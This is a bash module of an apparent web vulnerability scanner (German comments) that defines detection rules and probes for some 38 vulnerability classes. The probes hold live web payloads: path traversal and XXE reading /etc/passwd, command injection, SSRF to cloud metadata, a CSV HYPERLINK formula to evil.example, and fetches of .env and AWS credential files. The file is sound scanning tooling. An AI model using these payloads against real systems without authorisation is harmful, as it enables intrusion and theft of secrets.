# =============================================================================
# ARTEXLight – lib/classes.sh   Klassen-Registry (Indikator + Probe je Klasse)
# =============================================================================
# EINE Vuln-Klasse = ein Slug + applies_<slug>() + probe_<slug>() hier,
# + prompts/check-<slug>.txt (LLM-Checkliste) + docs/classes/<slug>.md.
# Funktionsnamen nutzen '_' statt '-' (bash); al-chunks/al-probe übersetzen das.
#
# KONTRAKT (beide Funktionen, feste Reihenfolge):
#   applies_<slug> "$url" "$method" "$params"   -> return 0 wenn Kandidat
#   probe_<slug>   "$url" "$method" "$params"   -> Belege nach stdout
# $1=url  $2=method(GET/POST/...)  $3=params(kommagetrennte Query-Param-Namen)
# probe_* schreiben Belege nach stdout (al-probe rahmt/sammelt); NUR via al_curl!
# =============================================================================

AL_ALL_CLASSES="cors sec-headers cookie-flags http-methods info-leak exposed-files dir-listing open-redirect reflected-xss sqli-error path-traversal command-injection host-header secrets-in-js missing-sri mixed-content verbose-errors graphql-introspection auth-missing idor api-pii-leak cache-sensitive clickjacking csrf rate-limit"

_hasp(){ printf '%s' "$1" | grep -qiE "$2"; }          # $1=params $2=regex
_url(){  printf '%s' "$1" | grep -qiE "$2"; }          # $1=url    $2=regex
_html(){ ! printf '%s' "$1" | grep -qiE '\.(js|json|css|png|jpg|svg|zip|ico|woff2?)$'; }
_base(){ printf '%s://%s' "${AL_TARGET%%://*}" "$(al_host_of "$AL_TARGET")"; }
# Canary dekodiert = ALXr3fl<b>x9</b> ; URL-kodiert gesendet (sonst curl-Fehler)
XSS_CANARY='ALXr3fl%3Cb%3Ex9%3C%2Fb%3E'

# ------- cors : Cross-Origin-Resource-Sharing-Fehlkonfiguration --------------
applies_cors(){ _url "$1" '/api|/graphql|/gql'; }
probe_cors(){ echo "## normal"; al_curl GET "$1"; echo "## fremder Origin"; al_curl GET "$1" -H "Origin: https://evil.example"; }

# ------- sec-headers : fehlende/schwache Security-Response-Header -------------
applies_sec_headers(){ _url "$1" '(/$|/admin|/account|/dashboard|/login|/profile|/settings)'; }
probe_sec_headers(){ al_curl "${2:-GET}" "$1"; }

# ------- cookie-flags : Set-Cookie ohne HttpOnly/Secure/SameSite -------------
applies_cookie_flags(){ [ "${2:-GET}" = POST ] || _url "$1" '(login|signin|auth|session|account)'; }
probe_cookie_flags(){ al_curl "${2:-GET}" "$1"; }

# ------- http-methods : gefährliche Methoden aktiv (TRACE/PUT/DELETE) --------
applies_http_methods(){ _url "$1" '/$'; }
probe_http_methods(){ echo "## OPTIONS"; al_curl OPTIONS "$1"; echo "## TRACE"; al_curl TRACE "$1"; }

# ------- info-leak : Server-/Framework-Banner, Versionen ---------------------
applies_info_leak(){ _url "$1" '/$'; }
probe_info_leak(){ al_curl GET "$1"; }

# ------- exposed-files : erreichbare .env/.git/Backups -----------------------
applies_exposed_files(){ _url "$1" '/$'; }
probe_exposed_files(){ local b p; b="$(_base)"
  for p in /.env /.git/config /.git/HEAD /backup.zip /config.php.bak /.DS_Store /server-status /.aws/credentials; do
    echo "## $p"; al_curl GET "$b$p"; done; }

# ------- dir-listing : offene Verzeichnisauflistung --------------------------
applies_dir_listing(){ _url "$1" '(/$|/files|/uploads|/static|/assets|/images|/backup)'; }
probe_dir_listing(){ al_curl GET "$1"; }

# ------- open-redirect : ungeprüfte Weiterleitungsziele ----------------------
applies_open_redirect(){ _hasp "$3" '(url|redirect|next|return|dest|to|target|continue|goto)' || _url "$1" '(redirect|/go|/out|/link)'; }
probe_open_redirect(){ echo "## evil Ziel"; al_curl GET "$(al_payload_url "$1" 'https://evil.example/pwn')"; }

# ------- reflected-xss : ungefilterte Reflexion von Eingaben -----------------
applies_reflected_xss(){ [ -n "$3" ]; }
probe_reflected_xss(){ echo "## canary $XSS_CANARY"; al_curl GET "$(al_payload_url "$1" "$XSS_CANARY")"; }

# ------- sqli-error : fehlerbasierte SQL-Injection ---------------------------
applies_sqli_error(){ [ -n "$3" ]; }
probe_sqli_error(){ echo "## single quote"; al_curl GET "$(al_payload_url "$1" "%27")"; echo "## double quote"; al_curl GET "$(al_payload_url "$1" "%22")"; }

# ------- path-traversal : Datei-Parameter erlaubt ../ ------------------------
applies_path_traversal(){ _hasp "$3" '(file|path|doc|download|page|template|include|load|read|name)' || _url "$1" '(download|/file|/doc|/static)'; }
probe_path_traversal(){ echo "## ../etc/passwd"; al_curl GET "$(al_payload_url "$1" '../../../../etc/passwd')"; }

# ------- command-injection : Shell-Metazeichen in Parametern -----------------
applies_command_injection(){ _hasp "$3" '(host|cmd|ping|ip|domain|exec|run|target|addr)' || _url "$1" '(ping|exec|/run|/cmd)'; }
probe_command_injection(){ echo "## ; id"; al_curl GET "$(al_payload_url "$1" 'localhost;id')"; }

# ------- host-header : Host-Header-Injection (Reset-Poisoning) ---------------
applies_host_header(){ _url "$1" '(reset|forgot|password|/link|/token|/verify)'; }
probe_host_header(){ echo "## fremder Host"; al_curl GET "$1" -H "Host: evil.example"; }

# ------- secrets-in-js : Schlüssel/Token in ausgeliefertem JS ----------------
applies_secrets_in_js(){ _url "$1" '\.js($|\?)'; }
probe_secrets_in_js(){ al_curl GET "$1"; }

# ------- missing-sri : externe Skripte ohne Subresource-Integrity ------------
applies_missing_sri(){ _html "$1" && _url "$1" '(/$|dashboard|account|admin|app|index)'; }
probe_missing_sri(){ al_curl GET "$1"; }

# ------- mixed-content : Seite bindet Cross-Origin-http-Ressourcen ----------
applies_mixed_content(){ _html "$1" && _url "$1" '(/$|dashboard|account|admin|app|index)'; }
probe_mixed_content(){ al_curl GET "$1"; }

# ------- verbose-errors : Stacktraces/Interna bei Fehlern --------------------
applies_verbose_errors(){ [ -n "$3" ] || _url "$1" '(crash|error|/debug)'; }
probe_verbose_errors(){ echo "## malformed input"; al_curl GET "$(al_payload_url "$1" "%27%22%3C%3E%7B%7B7%2a7%7D%7D")"
  echo "## /crash"; al_curl GET "$(_base)/crash"; }

# ------- graphql-introspection : Introspection offen -------------------------
applies_graphql_introspection(){ _url "$1" '(graphql|/gql|/api/graph)'; }
probe_graphql_introspection(){
  echo "## GET introspection"; al_curl GET "$(al_payload_url "$1" 'query%7B__schema%7Btypes%7Bname%7D%7D%7D')"
  echo "## POST introspection"; al_curl POST "$1" -H 'Content-Type: application/json' --data '{"query":"query{__schema{types{name}}}"}'; }

# ------- auth-missing : sensible Fläche ohne Authentisierung ------------------
applies_auth_missing(){ _url "$1" '(admin|internal|debug|actuator|manage|/console|dashboard|/account|/users|/config)'; }
probe_auth_missing(){ echo "## ohne Credentials"; al_curl GET "$1"; }

# ------- idor : unautorisierter Objektzugriff über IDs -----------------------
applies_idor(){ _hasp "$3" '(^|,)(id|uuid|user|account|order|nr|num|pid|oid|key)($|,)'; }
probe_idor(){ echo "## id=1"; al_curl GET "$(al_payload_url "$1" '1')"; echo "## id=2 (fremd)"; al_curl GET "$(al_payload_url "$1" '2')"; }

# ------- api-pii-leak : API gibt übermäßig PII/Geheimnisse zurück ------------
applies_api_pii_leak(){ _url "$1" '(/api|/users|/profile|/export|/account|/orders?)'; }
probe_api_pii_leak(){ al_curl GET "$1"; }

# ------- cache-sensitive : sensible Antwort cachebar -------------------------
applies_cache_sensitive(){ _url "$1" '(account|profile|admin|dashboard|settings|/api)'; }
probe_cache_sensitive(){ al_curl GET "$1"; }

# ------- clickjacking : Seite rahmbar (kein XFO/frame-ancestors) -------------
applies_clickjacking(){ _html "$1" && _url "$1" '(/$|account|admin|dashboard|login|settings|profile)'; }
probe_clickjacking(){ al_curl GET "$1"; }

# ------- csrf : zustandsändernder POST ohne Token/Origin-Prüfung -------------
applies_csrf(){ [ "${2:-GET}" = POST ]; }
probe_csrf(){ echo "## POST ohne CSRF-Token / fremder Origin"; al_curl POST "$1" -H "Origin: https://evil.example" --data 'x=1'; }

# ------- rate-limit : keine Drosselung sensibler Endpunkte -------------------
applies_rate_limit(){ _url "$1" '(login|signin|auth|reset|password|/token|/otp)' || [ "${2:-GET}" = POST ]; }
probe_rate_limit(){ local i; echo "## 8 schnelle Requests – Status je Antwort:"
  for i in $(seq 8); do al_curl "${2:-GET}" "$1" --data 'x=1' 2>/dev/null | grep -m1 -E '^HTTP/'; done; }

# =============================================================================
# Erweiterte Klassen (13). Gleicher Kontrakt wie oben, eigene Proben.
# =============================================================================

# ------- ssti : Template-Ausdrücke im Parameter werden serverseitig ausgewertet
applies_ssti(){ _hasp "$3" '(name|template|tpl|msg|message|text|title|greet|subject)' || _url "$1" '(greet|render|preview|template)'; }
probe_ssti(){ echo "## Ausdruck {{7*7}} (erwartet: 49 statt Rohtext)"; al_curl GET "$(al_payload_url "$1" '%7B%7B7%2A7%7D%7D')"
  echo '## Ausdruck ${7*7}'; al_curl GET "$(al_payload_url "$1" '%24%7B7%2A7%7D')"; }

# ------- crlf-injection : Zeilenumbruch im Parameter landet im Response-Header
applies_crlf_injection(){ _hasp "$3" '(lang|locale|redirect|next|return|ref|callback|header)' || _url "$1" '(setlang|/lang|redirect)'; }
probe_crlf_injection(){ echo "## %0d%0a + eigener Header X-Alx-Injected"; al_curl GET "$(al_payload_url "$1" 'de%0d%0aX-Alx-Injected:%20yes')"; }

# ------- nosql-injection : Query-Operatoren statt Werten werden akzeptiert -----
applies_nosql_injection(){ _url "$1" '(/api/|find|query|search|lookup)' && { [ -n "$3" ] || [ "${2:-GET}" = POST ]; }; }
probe_nosql_injection(){ local base="${1%%\?*}" name="${3%%,*}"; name="${name:-user}"
  echo "## GET $name[\$ne]=alx (Operator statt Wert)"; al_curl GET "$base?${name}%5B%24ne%5D=alx"
  echo "## POST JSON mit {\"\$ne\": null}"; al_curl POST "$base" -H 'Content-Type: application/json' --data "{\"$name\":{\"\$ne\":null}}"; }

# ------- mass-assignment : Server übernimmt privilegierte Felder aus dem Body --
applies_mass_assignment(){ [ "${2:-GET}" = POST ] && _url "$1" '(register|signup|/users|account|profile)'; }
probe_mass_assignment(){ echo "## POST mit zusätzlichen Rechte-Feldern (isAdmin, role)"
  al_curl POST "$1" -H 'Content-Type: application/json' --data '{"username":"alx-probe","isAdmin":true,"role":"admin"}'; }

# ------- jwt-weak : ausgegebene JWTs ohne Signatur oder mit schwachen Claims ---
applies_jwt_weak(){ _url "$1" '(token|jwt|/auth|login|session)'; }
probe_jwt_weak(){ local r t; r="$(al_curl GET "$1")"; printf '%s\n' "$r"
  for t in $(printf '%s' "$r" | grep -oE 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.?[A-Za-z0-9_-]*' | head -3); do
    echo "## JWT dekodiert (Header | Payload)"
    printf '%s | %s\n' "$(_b64url "${t%%.*}")" "$(t2="${t#*.}"; _b64url "${t2%%.*}")"; done; }
_b64url(){ local s="${1//-/+}"; s="${s//_//}"; while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d 2>/dev/null; }

# ------- cache-deception : statischer Suffix macht private Seite cachebar ------
applies_cache_deception(){ _html "$1" && _url "$1" '(profile|account|settings|dashboard|/me($|\?))'; }
probe_cache_deception(){ local base="${1%%\?*}"; echo "## Original"; al_curl GET "$1"
  echo "## mit statischem Suffix /alx.css"; al_curl GET "${base%/}/alx.css"; }

# ------- ssrf : Server ruft vom Client vorgegebene URLs ab --------------------
applies_ssrf(){ _hasp "$3" '(url|uri|link|src|source|fetch|proxy|image|feed|webhook|callback)' || _url "$1" '(fetch|proxy|preview|webhook|import)'; }
probe_ssrf(){ echo "## Cloud-Metadaten 169.254.169.254"; al_curl GET "$(al_payload_url "$1" 'http://169.254.169.254/latest/meta-data/')"
  echo "## file:// Schema"; al_curl GET "$(al_payload_url "$1" 'file:///etc/passwd')"; }

# ------- xxe : XML-Parser löst externe Entities auf ---------------------------
applies_xxe(){ _url "$1" '(xml|soap|wsdl|parse|import)'; }
probe_xxe(){ echo "## XML mit externer Entity auf /etc/passwd"
  al_curl POST "$1" -H 'Content-Type: application/xml' \
    --data '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY alx SYSTEM "file:///etc/passwd">]><r><v>&alx;</v></r>'; }

# ------- ldap-injection : Filter-Sonderzeichen verändern die LDAP-Suche -------
applies_ldap_injection(){ _url "$1" '(ldap|directory|/people)' || _hasp "$3" '(^|,)(uid|cn|dn|filter)($|,)'; }
probe_ldap_injection(){ echo "## Wildcard *"; al_curl GET "$(al_payload_url "$1" '%2A')"
  echo "## Klammer bricht den Filter: alx)("; al_curl GET "$(al_payload_url "$1" 'alx%29%28')"; }

# ------- csv-injection : Eingabe landet ungeschützt als Formel im CSV-Export --
applies_csv_injection(){ _url "$1" '(\.csv($|\?)|export)'; }
probe_csv_injection(){ echo '## Formel =HYPERLINK(...) als Wert'
  al_curl GET "$(al_payload_url "$1" '%3DHYPERLINK(%22https%3A%2F%2Fevil.example%22%2C%22x%22)')"; }

# ------- prototype-pollution : __proto__-Schlüssel verändern den Server-Zustand
applies_prototype_pollution(){ [ "${2:-GET}" = POST ] && _url "$1" '(/api/|settings|config|prefs|merge)'; }
probe_prototype_pollution(){ echo "## POST mit __proto__.alxpolluted"
  al_curl POST "$1" -H 'Content-Type: application/json' --data '{"__proto__":{"alxpolluted":"yes"}}'
  echo "## GET danach: taucht alxpolluted im Zustand auf?"; al_curl GET "$1"; }

# ------- debug-endpoints : Management-/Debug-Routen ohne Schutz erreichbar ----
applies_debug_endpoints(){ _url "$1" '/$'; }
probe_debug_endpoints(){ local b p; b="$(_base)"
  for p in /actuator /actuator/env /actuator/health /debug/vars /debug/pprof/ /_profiler /phpinfo.php /__debug__/; do
    echo "## $p"; al_curl GET "$b$p"; done; }

# ------- api-key-in-url : Zugangsdaten stehen im Query-String ----------------
applies_api_key_in_url(){ _hasp "$3" '(api_?key|apikey|access_token|token|secret|auth|sig|key)'; }
probe_api_key_in_url(){ echo "## Request wie gefunden (Credential im Query)"; al_curl GET "$1"
  echo "## ohne Query zum Vergleich"; al_curl GET "${1%%\?*}"; }

AL_ALL_CLASSES="$AL_ALL_CLASSES ssti crlf-injection nosql-injection mass-assignment jwt-weak cache-deception ssrf xxe ldap-injection csv-injection prototype-pollution debug-endpoints api-key-in-url"
